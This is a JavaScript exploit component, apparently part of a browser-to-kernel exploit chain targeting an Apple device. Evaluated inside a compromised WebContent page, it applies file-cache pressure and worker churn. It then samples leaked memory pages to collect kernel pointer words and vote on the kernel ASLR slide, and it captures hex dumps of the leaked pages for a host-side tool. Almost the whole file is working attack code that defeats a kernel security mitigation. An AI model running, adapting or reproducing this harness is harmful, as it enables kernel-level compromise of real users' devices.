/* Non-button one-shot KASLR grooming harness (standalone sampler).
 *
 * Runs entirely from the held WebContent page: prime residual file-cache
 * pressure, settle, churn a worker burst, then sample decmpfs draws across
 * several fresh sessions at high cadence.  Votes words (chain links +
 * bandLos) against the in-page kernelcache voter when present, accumulates
 * words across runs (window.__kasAllWords), and snapshots full 64 KiB draws
 * for the host voter fallback (tools/kaslr_slide_host.py --hex-file).
 *
 * Configure with window.__kasOneCfg = { ... } before evaluating.
 * State is exposed as window.__kasOne; poll with tmp/oneshot_read.js.
 *
 * Usage: this file is an eval *body* for the WebInspector channel used in
 * this repo's Air workflow (wrapped as `(function(){ ... })()`).  Prefix it
 * with a `window.__kasOneCfg = {...};` line, send it to the held page, then
 * poll with kaslr_oneshot_read.js and clean pressure with
 * kaslr_oneshot_cleanup.js.  It never reboots or touches the recovery loop.
 */
var W = window, k = W.sys && W.sys.kaslr, sys = W.sys;
if (!k) return "no-kaslr";
if (W.__kasOne && W.__kasOne.running) return "already-running samples=" + W.__kasOne.samples;
var cfg = W.__kasOneCfg || {};
function num(v, d) { v = Number(v); return isFinite(v) ? v : d; }
var C = {
  pressureCalls: num(cfg.pressureCalls, 20),
  pressureTargetGiB: num(cfg.pressureTargetGiB, 14),
  pressureBufMB: num(cfg.pressureBufMB, 8),
  callsPerPressureFile: num(cfg.callsPerPressureFile, 2),
  settleMs: num(cfg.settleMs, 30000),
  workers: num(cfg.workers, 120),
  workerIdleMs: num(cfg.workerIdleMs, 17000),
  workerCpuLoop: cfg.workerCpuLoop !== false,
  sessions: num(cfg.sessions, 4),
  maxSamples: num(cfg.maxSamples, 220),
  paceMs: num(cfg.paceMs, 250),
  pokeEvery: num(cfg.pokeEvery, 8),
  pokesMax: num(cfg.pokesMax, 12),
  pokeBufMB: num(cfg.pokeBufMB, 1),
  headEatKB: num(cfg.headEatKB, 0),
  headEatRing: num(cfg.headEatRing, 64),
  kptrAlert: num(cfg.kptrAlert, 50),
  bandLosAt: num(cfg.bandLosAt, 16),
  captureHexKptr: num(cfg.captureHexKptr, 30),
  captureHexMax: num(cfg.captureHexMax, 2),
  stopOnChain: cfg.stopOnChain !== false,
  keepPressure: cfg.keepPressure !== false,
  sweepAllAtFinish: cfg.sweepAllAtFinish === true,
  gcBefore: cfg.gcBefore !== false,
  holdMB: num(cfg.holdMB, 0),
  knownSlide: String(cfg.knownSlide || "0x44228000"),
  bfreeFloorGiB: num(cfg.bfreeFloorGiB, 8)
};
if (C.holdMB > 128 && C.workers > 160) { C.workers = 160; }
function holdState() {
  var st = null;
  try { st = sys.status(); } catch (e) {}
  return {
    w18status: (typeof W.w18status !== "undefined" ? W.w18status : null),
    w18ready: (typeof W.w18ready !== "undefined" ? W.w18ready : null),
    pg: W.__pg ? W.__pg.g : null,
    S: st ? String(st.S) : null
  };
}
function holdWhy(base) {
  var h = holdState();
  if (String(h.w18status) !== String(base.w18status)) return "w18status " + base.w18status + "->" + h.w18status;
  if (String(h.pg) !== String(base.pg)) return "pg " + base.pg + "->" + h.pg;
  if (String(h.S) !== String(base.S)) return "S " + base.S + "->" + h.S;
  return null;
}
var base = holdState();
if (base.w18status !== "ready" || base.pg !== 1 || String(base.S) !== "0x1f258000")
  return "baseline-bad " + JSON.stringify(base);
var T = W.__kasOne = {
  running: true, done: false, cfg: C, t0: Date.now(),
  log: [], stop: null, err: null, abort: null, phase: "start",
  samples: 0, ok: 0, fail: 0, foreign: 0, kptrMax: 0, kptrSum: 0,
  chainPages: 0, chainBest: 0, framePairs: 0, stackPages: 0,
  words: [], wordSeen: {}, vote: null, knownMatch: null,
  pressureCalls: 0, pressureBytes: 0, pressureFiles: [], residualGiB0: null,
  workers: 0, spawnFail: 0, liveWorkers: [], pokes: 0, pokeBytes: 0,
  sessions: [], sessClosed: [], gcErr: null,
  holdCheck: null, hist: [], hits: [], kptrHist: [], chainDetails: [],
  snapHex: [], snapMeta: [], distinctFirst32: {}, distinctCount: 0,
  dupDraws: 0, bandLosFed: 0, bfree: null, sweep: null, holdReleased: true,
  eatRing: [], eatKB: 0
};
try {
  if (W.__kasAllWords && W.__kasAllWords.length && W.__kasAllWords.length <= 2048) {
    for (var ai = 0; ai < W.__kasAllWords.length; ai++) {
      var av = Number(W.__kasAllWords[ai]) >>> 0;
      if (av && !T.wordSeen[av] && T.words.length < 2048) { T.wordSeen[av] = 1; T.words.push(av); }
    }
    T.seededWords = W.__kasAllWords.length;
  }
} catch (eSeed) {}
function log(s) {
  T.log.push(new Date().toISOString().slice(11, 19) + " " + s);
  if (T.log.length > 600) T.log.shift();
}
function sleep(ms) { return new Promise(function (res) { setTimeout(res, ms); }); }
function pushWord(lo) {
  if (!lo) return false;
  var v = lo >>> 0;
  if (!v || T.wordSeen[v] || T.words.length >= 2048) return false;
  T.wordSeen[v] = 1;
  T.words.push(v);
  try {
    if (!W.__kasAllSeen) W.__kasAllSeen = {};
    if (!W.__kasAllWords) W.__kasAllWords = [];
    if (!W.__kasAllSeen[v]) { W.__kasAllSeen[v] = 1; W.__kasAllWords.push(v); }
  } catch (e) {}
  return true;
}
function isFeBand(view, o) {
  return view[o + 5] === 0xfe && view[o + 6] === 0xff && view[o + 7] === 0xff &&
    !(view[o] === 0xff && view[o + 1] === 0xff && view[o + 2] === 0xff &&
      view[o + 3] === 0xff && view[o + 4] === 0xff);
}
function harvest(view) {
  var out = { pairs: 0, added: 0 };
  if (!view || view.length < 65536) return out;
  for (var p = 0; p < 4; p++) {
    var pb = p * 16384;
    for (var o = 0; o + 16 <= 16384; o += 16) {
      var off = pb + o;
      if (!isFeBand(view, off)) continue;
      var tgt = view[off] | ((view[off + 1] & 0x3f) << 8);
      if ((tgt & 15) || tgt <= o || tgt + 8 >= 16384) continue;
      var x30 = off + 8;
      if (view[x30 + 4] !== 0x00) continue;
      var lo = (view[x30] | (view[x30 + 1] << 8) |
        (view[x30 + 2] << 16) | (view[x30 + 3] << 24)) >>> 0;
      if (!lo) continue;
      out.pairs++;
      if (pushWord(lo)) out.added++;
    }
  }
  if (out.pairs) { T.framePairs += out.pairs; T.stackPages++; }
  return out;
}
function collectChain(r) {
  var st = r && r.stats ? r.stats : null;
  if (!st) return;
  var det = Array.isArray(st.chainDetails) ? st.chainDetails : [];
  for (var i = 0; i < det.length; i++) {
    if (T.chainDetails.length < 16) T.chainDetails.push(det[i]);
    var links = det[i] && det[i].links ? det[i].links : [];
    for (var j = 0; j < links.length; j++) {
      var lk = links[j] || {};
      var raw = lk.retLo != null ? lk.retLo : lk.ret;
      if (raw == null) continue;
      var lo = 0;
      if (typeof raw === "string") lo = parseInt(raw.replace(/^0x/i, ""), 16) >>> 0;
      else if (typeof raw === "number") lo = raw >>> 0;
      pushWord(lo);
    }
  }
}
function decisive(v) {
  if (!v) return false;
  var b = v.bestVotes || 0, r = v.runnerUpVotes || 0;
  if (String(v.bestSlide) === C.knownSlide && b >= 3 && (r === 0 || b >= 2 * r)) {
    T.knownMatch = { slide: v.bestSlide, votes: b, ru: r, samples: T.samples };
    return true;
  }
  if (b < 4) return false;
  if (r > 0 && b < 2 * r && b < 6) return false;
  return true;
}
function hexView(v) {
  var out = "";
  for (var q = 0; q < v.length; q++) { var bb = v[q]; out += (bb < 16 ? "0" : "") + bb.toString(16); }
  return out;
}
function forceGC(rounds) {
  try {
    for (var r = 0; r < rounds; r++) {
      var junk = new W.ArrayBuffer(256 * 1024 * 1024);
      var v = new W.Uint8Array(junk);
      for (var i = 0; i < v.length; i += 65536) v[i] = 1;
      junk = null;
    }
  } catch (e) { T.gcErr = String(e && e.message || e); }
}
function bfreeBlocks() {
  try {
    var st = sys.statfs(T.dir);
    if (!st) return null;
    T.bfree = st.bfree;
    var bs = Number(st.bsize) || 4096;
    return { bfree: Number(st.bfree), bsize: bs };
  } catch (e) { return null; }
}
function newPressSession(prefix) {
  var ps = k.openSession({ prefix: prefix || "ncpress" });
  if (!ps || !ps.ok) { T.pressErr = (ps && ps.e) || "open-fail"; return null; }
  T.pressList.push(ps);
  return ps;
}
function killWorkers(ws, url) {
  for (var i = 0; i < ws.length; i++) {
    try { ws[i].terminate(); } catch (e) {}
    var ix = T.liveWorkers.indexOf(ws[i]);
    if (ix >= 0) T.liveWorkers.splice(ix, 1);
  }
  try { if (url) W.URL.revokeObjectURL(url); } catch (e) {}
  return ws.length;
}
function makeBuf(mb, seed) {
  var BUF = Math.max(16, Math.round(mb * 1024 * 1024));
  var ab = new W.ArrayBuffer(BUF), u32 = new W.Uint32Array(ab);
  var x = seed >>> 0 || 0x5bf03635;
  for (var i = 0; i < u32.length; i++) { x ^= x << 13; x ^= x >>> 17; x ^= x << 5; u32[i] = x || 0x13572468; }
  var dp = k.dataPtr(ab);
  if (!dp || !dp.data) return null;
  var iov = new Uint8Array(16), dv = new DataView(iov.buffer);
  dv.setBigUint64(0, dp.data, true); dv.setBigUint64(8, BigInt(BUF), true);
  return { ab: ab, iov: iov, bytes: BUF };
}
function writeOnce(ps, buf) {
  return sys.b2.call("writev", { x0: BigInt(ps.fd), x1: "h+0x1500", x2: 1n },
    { prepare: function (ctx) { return ctx.writeBytes(0x1500, buf.iov); } });
}
async function primePressure() {
  T.phase = "prime";
  var target = C.pressureTargetGiB * 1073741824;
  var buf = makeBuf(C.pressureBufMB, 0x5bf03635);
  if (!buf) { finish("dataprt-fail"); return false; }
  T.pressBuf = buf;
  var calls = 0, ps = null, inFile = 0, added = 0;
  while (calls < C.pressureCalls) {
    var hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-during-prime"); return false; }
    var bf = bfreeBlocks();
    if (bf && bf.bfree * bf.bsize < C.bfreeFloorGiB * 1073741824) {
      log("DISK-GUARD bfree=" + Math.round(bf.bfree * bf.bsize / 1073741824) + " GiB < " + C.bfreeFloorGiB);
      break;
    }
    if (!ps || inFile >= C.callsPerPressureFile) { ps = newPressSession("ncpress"); if (!ps) { finish("press-open-fail"); return false; } inFile = 0; }
    var before = k.fstat(ps.fd);
    var beforeSz = (before && before.ok && before.size != null) ? Number(before.size) : 0;
    var rr = writeOnce(ps, buf);
    if (!rr || !rr.ok) { finish("writev-fail:" + JSON.stringify(rr && rr.e || rr)); return false; }
    calls++; inFile++; T.pressureCalls++;
    var aft = k.fstat(ps.fd);
    if (aft && aft.ok && aft.size != null) {
      var d = Number(aft.size) - beforeSz;
      if (d > 0) { added += d; T.pressureBytes += d; }
    }
    if (added >= target) break;
    await sleep(0);
  }
  log("prime calls=" + calls + " added~" + (added / 1073741824).toFixed(2) + " GiB totalFileBytes=" + T.pressureBytes);
  return true;
}
async function workerChurn(count, idleMs) {
  var src = C.workerCpuLoop ?
    "var x=0;for(var i=0;i<300000;i++)x=(x+Math.sqrt(i))|0;self.postMessage(x);self.onmessage=function(e){ if(e.data==='ping') self.postMessage('pong'); };" :
    "self.onmessage=function(e){ if(e.data==='ping') self.postMessage('pong'); };";
  var url = W.URL.createObjectURL(new W.Blob([src], { type: "text/javascript" }));
  var ws = [];
  for (var i = 0; i < count; i++) {
    try { var w = new W.Worker(url); w.postMessage("ping"); ws.push(w); T.liveWorkers.push(w); }
    catch (e) { T.spawnFail++; break; }
  }
  await sleep(idleMs);
  killWorkers(ws, url);
  T.workers += ws.length;
  return ws.length;
}
async function poke() {
  if (!T.pokeSession) {
    T.pokeSession = newPressSession("ncpress");
    if (!T.pokeSession) return;
    T.pokeBuf = makeBuf(C.pokeBufMB, 0x6d2b79f5);
    if (!T.pokeBuf) return;
  }
  var bf = bfreeBlocks();
  if (bf && bf.bfree * bf.bsize < C.bfreeFloorGiB * 1073741824) return;
  var rr = writeOnce(T.pokeSession, T.pokeBuf);
  if (rr && rr.ok) { T.pokes++; T.pokeBytes += T.pokeBuf.bytes * 34; }
}
function closeAll() {
  for (var i = 0; i < T.sessions.length; i++) {
    try { var c = T.sessions[i].close(); T.sessClosed.push(!!(c && c.ok)); } catch (e) { T.sessClosed.push(false); }
  }
  T.sessions = [];
  for (var w = T.liveWorkers.length - 1; w >= 0; w--) { try { T.liveWorkers[w].terminate(); } catch (e) {} }
  T.liveWorkers = [];
  var pl = T.pressList || [];
  var keep = C.keepPressure && !C.sweepAllAtFinish;
  if (!keep) {
    var tr = 0, err = 0;
    for (var p = 0; p < pl.length; p++) {
      try {
        if (k.truncatePath && pl[p].path) { var r = k.truncatePath(pl[p].path, 1); if (r && r.ok) tr++; else err++; }
      } catch (e2) { err++; }
    }
    T.sweep = { truncated: tr, errors: err, kept: 0 };
  } else {
    T.sweep = { truncated: 0, errors: 0, kept: pl.length };
  }
  for (var q = 0; q < pl.length; q++) { try { pl[q].close(); } catch (e3) {} }
  if (T.pokeSession) { try { T.pokeSession.close(); } catch (e4) {} }
}
function finish(reason) {
  if (T.done) return;
  T.done = true; T.running = false; T.stop = reason; T.elapsedMs = Date.now() - T.t0;
  try { closeAll(); } catch (e) { T.closeErr = String(e && e.message || e); }
  T.holdCheck = holdState();
  log("FINISH " + reason + " samples=" + T.samples + " ok=" + T.ok + " fail=" + T.fail +
    " kptrMax=" + T.kptrMax + " chainPages=" + T.chainPages + " chainBest=" + T.chainBest +
    " framePairs=" + T.framePairs + " stackPages=" + T.stackPages +
    " words=" + T.words.length + " distinct=" + T.distinctCount + " dup=" + T.dupDraws +
    (T.knownMatch ? " KNOWN-SLIDE-MATCH=" + JSON.stringify(T.knownMatch) : "") +
    " vote=" + (T.vote ? T.vote.bestSlide + " " + T.vote.bestVotes + " vs " + T.vote.runnerUpVotes : "none") +
    " hold=" + JSON.stringify(T.holdCheck));
}
async function run() {
  try {
    /* yield first so the eval call returns immediately and the hold
     * watchdog keeps seeing beacons while the harness runs. */
    await sleep(0);
    T.dir = (function () { try { var cr = k.containerPath(); return cr && cr.root ? cr.root + "/tmp" : null; } catch (e) { return null; } })();
    log("baseline ok " + JSON.stringify(base) + " cfg=" + JSON.stringify(C));
    if (!T.dir) { finish("no-container"); return; }
    T.pressList = [];
    /* residual pressure inventory */
    try {
      var ls = sys.listdir(T.dir), arr = (ls && ls.entries) || [], total = 0;
      for (var i = 0; i < arr.length; i++) {
        var e = arr[i];
        if (!e || e.type !== "file" || !/^(ncpress|ncprobe|nck)/.test(e.name || "")) continue;
        var st = sys.stat64(T.dir + "/" + e.name);
        if (st && !st.e && st.size != null) total += Number(st.size);
        if ((i & 31) === 31) await sleep(0);
      }
      T.residualGiB0 = +(total / 1073741824).toFixed(3);
    } catch (eInv) { T.residualGiB0 = null; }
    log("residual pressure ~" + T.residualGiB0 + " GiB bfree=" + JSON.stringify(bfreeBlocks()));
    var cw = null;
    try { var f = document.getElementById("nc8x-hb-frame"); cw = f && f.contentWindow; } catch (eF) {}
    var decoded = null;
    if (cw && typeof cw.loadKaslrCandidates === "function") {
      try { decoded = await cw.loadKaslrCandidates(); T.voter = true; log("candidates=" + decoded.candidateCount + " uuid=" + (decoded.meta && decoded.meta.kernel_uuid)); }
      catch (eD) { log("voter load failed: " + String(eD && eD.message || eD)); }
    } else { log("no iframe voter; words only + host vote"); }

    if (C.gcBefore) { T.phase = "gc"; forceGC(2); log("gc done err=" + T.gcErr); }

    if (C.holdMB > 0) {
      T.phase = "hold";
      var chunks = [];
      var got = 0;
      while (got < C.holdMB) {
        var n = Math.min(16, C.holdMB - got);
        var u = new W.Uint32Array(n * 1024 * 1024 / 4);
        for (var ui = 0; ui < u.length; ui += 1024) u[ui] = (ui * 2654435761) | 0;
        chunks.push(u); got += n;
      }
      T.chunks = chunks; T.holdReleased = false; T.holdMB = got;
      log("hold allocated " + got + " MB");
    }

    if (!(await primePressure())) return;
    var hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-after-prime"); return; }

    T.phase = "settle";
    log("settle " + C.settleMs + "ms");
    await sleep(C.settleMs);
    hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-after-settle"); return; }

    T.phase = "churn";
    log("worker burst " + C.workers + " idle=" + C.workerIdleMs + "ms cpuLoop=" + C.workerCpuLoop);
    var nw = await workerChurn(C.workers, C.workerIdleMs);
    log("workers spawned+terminated=" + nw + " spawnFail=" + T.spawnFail + " total=" + T.workers);
    hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-after-churn"); return; }

    T.phase = "open";
    for (var si = 0; si < C.sessions; si++) {
      var ss = k.openSession({});
      if (!ss || !ss.ok) { finish("sess-open-fail:" + ((ss && ss.e) || "")); return; }
      T.sessions.push(ss);
    }
    log("sampling sessions=" + T.sessions.length);

    T.phase = "sample";
    for (var s = 1; s <= C.maxSamples; s++) {
      hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-sample-" + s); return; }
      if (C.pokeEvery > 0 && s % C.pokeEvery === 0 && T.pokes < C.pokesMax) {
        await poke();
      }
      if (C.headEatKB > 0) {
        /* consume a few free-list head pages without writing file cache, so
         * the next 4-page draw cannot return its own previous output. */
        try {
          var he = new W.Uint32Array(C.headEatKB * 256);
          for (var hi = 0; hi < he.length; hi += 1024) he[hi] = s;
          T.eatRing.push(he); T.eatKB += C.headEatKB;
          while (T.eatRing.length > C.headEatRing) T.eatRing.shift();
        } catch (eEat) { T.eatErr = String(eEat && eEat.message || eEat); }
      }
      var sess = T.sessions[(s - 1) % T.sessions.length];
      var r = null;
      try { r = sess.sample({}); } catch (eS) { finish("sample-throw-" + s + ":" + String(eS && eS.message || eS)); return; }
      T.samples++;
      if (r && r.ok && r.stats) {
        T.ok++;
        var st = r.stats;
        T.foreign += st.foreign || 0;
        T.kptrSum += st.kptrCount || 0;
        if ((st.kptrCount || 0) > T.kptrMax) T.kptrMax = st.kptrCount || 0;
        var f32 = String(st.first32 || "");
        if (f32 && !T.distinctFirst32[f32]) { T.distinctFirst32[f32] = 1; T.distinctCount++; } else { T.dupDraws++; }
        if ((st.kptrCount || 0) >= 1) {
          if (T.kptrHist.length < 120) T.kptrHist.push({ s: s, k: st.kptrCount || 0, f: st.foreign || 0, cp: st.chainPages || 0, cb: st.chainBest || 0 });
          if ((st.kptrCount || 0) >= C.bandLosAt && Array.isArray(st.bandLos)) {
            for (var bl = 0; bl < st.bandLos.length && T.words.length < 2048; bl++) { if (pushWord(st.bandLos[bl])) T.bandLosFed++; }
            log("bandLos fed at sample " + s + " kptr=" + st.kptrCount + " total=" + T.bandLosFed);
          }
        }
        if (st.chainPages) {
          T.chainPages += st.chainPages;
          if (st.chainBest > T.chainBest) T.chainBest = st.chainBest;
          T.hits.push({ s: s, kptr: st.kptrCount || 0, chainPages: st.chainPages, chainBest: st.chainBest, foreign: st.foreign || 0 });
          log("CHAIN sample " + s + " chainPages=" + st.chainPages + " chainBest=" + st.chainBest + " kptr=" + st.kptrCount);
        }
        if ((st.kptrCount || 0) >= C.kptrAlert && T.hits.length < 80) {
          T.hits.push({ s: s, kptr: st.kptrCount || 0, chainPages: st.chainPages || 0, chainBest: st.chainBest || 0, foreign: st.foreign || 0 });
          log("KPTR-ALERT sample " + s + " kptr=" + st.kptrCount + " chainPages=" + st.chainPages);
        }
        collectChain(r);
        if (T.snapHex.length < C.captureHexMax && ((st.kptrCount || 0) >= C.captureHexKptr || st.chainPages)) {
          var vv = k.state && k.state.view;
          if (vv) {
            T.snapHex.push(hexView(vv));
            T.snapMeta.push({ s: s, kptr: st.kptrCount || 0, chainPages: st.chainPages || 0, chainBest: st.chainBest || 0, foreign: st.foreign || 0, first32: st.first32, chainDetails: st.chainDetails || [] });
            log("CAPTURED hex sample " + s + " kptr=" + (st.kptrCount || 0) + " idx=" + (T.snapHex.length - 1));
          }
        }
      } else {
        T.fail++;
        T.failE = String((r && r.e) || "sample-fail");
        log("sample-fail " + s + " e=" + T.failE);
        if (T.fail >= 5) { finish("too-many-sample-fails"); return; }
      }
      var hp = harvest(k.state && k.state.view);
      if (T.words.length && decoded && (s === 1 || s % 3 === 0 || hp.pairs || T.chainPages)) {
        try { T.vote = cw.kaslrVoteWords(T.words, decoded); } catch (eV) { T.voteErr = String(eV && eV.message || eV); }
      }
      T.hist.push([s, (r && r.stats ? r.stats.kptrCount || 0 : -1), (r && r.stats ? r.stats.chainPages || 0 : 0), hp.pairs, T.pokes]);
      if (s === 1 || s % 10 === 0 || hp.pairs || (r && r.stats && r.stats.chainPages) || decisive(T.vote)) {
        log("sample " + s + "/" + C.maxSamples + " ok=" + T.ok + " fail=" + T.fail +
          " foreign=" + T.foreign + " kptrMax=" + T.kptrMax + " framePairs=" + T.framePairs +
          " stackPages=" + T.stackPages + " chainPages=" + T.chainPages + " chainBest=" + T.chainBest +
          " words=" + T.words.length + " distinct=" + T.distinctCount + " dup=" + T.dupDraws + " pokes=" + T.pokes +
          (T.vote ? " vote=" + T.vote.bestSlide + " " + T.vote.bestVotes + " vs " + T.vote.runnerUpVotes : ""));
      }
      if (decisive(T.vote)) { finish("decisive " + T.vote.bestSlide + " " + T.vote.bestVotes + "vs" + T.vote.runnerUpVotes); return; }
      if (C.stopOnChain && T.chainPages > 0 && T.chainBest >= 3) { finish("chain-found s=" + s + " best=" + T.chainBest); return; }
      await sleep(C.paceMs);
    }
    finish("max-samples");
  } catch (e) {
    T.err = String(e && (e.stack || e.message) || e);
    log("ERR " + T.err);
    finish("throw");
  }
}
T.stopNow = function (reason) { try { finish(reason || "manual-stop"); } catch (e) {} return T.stop; };
T.read = function () { return T; };
run();
return "started oneshot cfg=" + JSON.stringify(C);
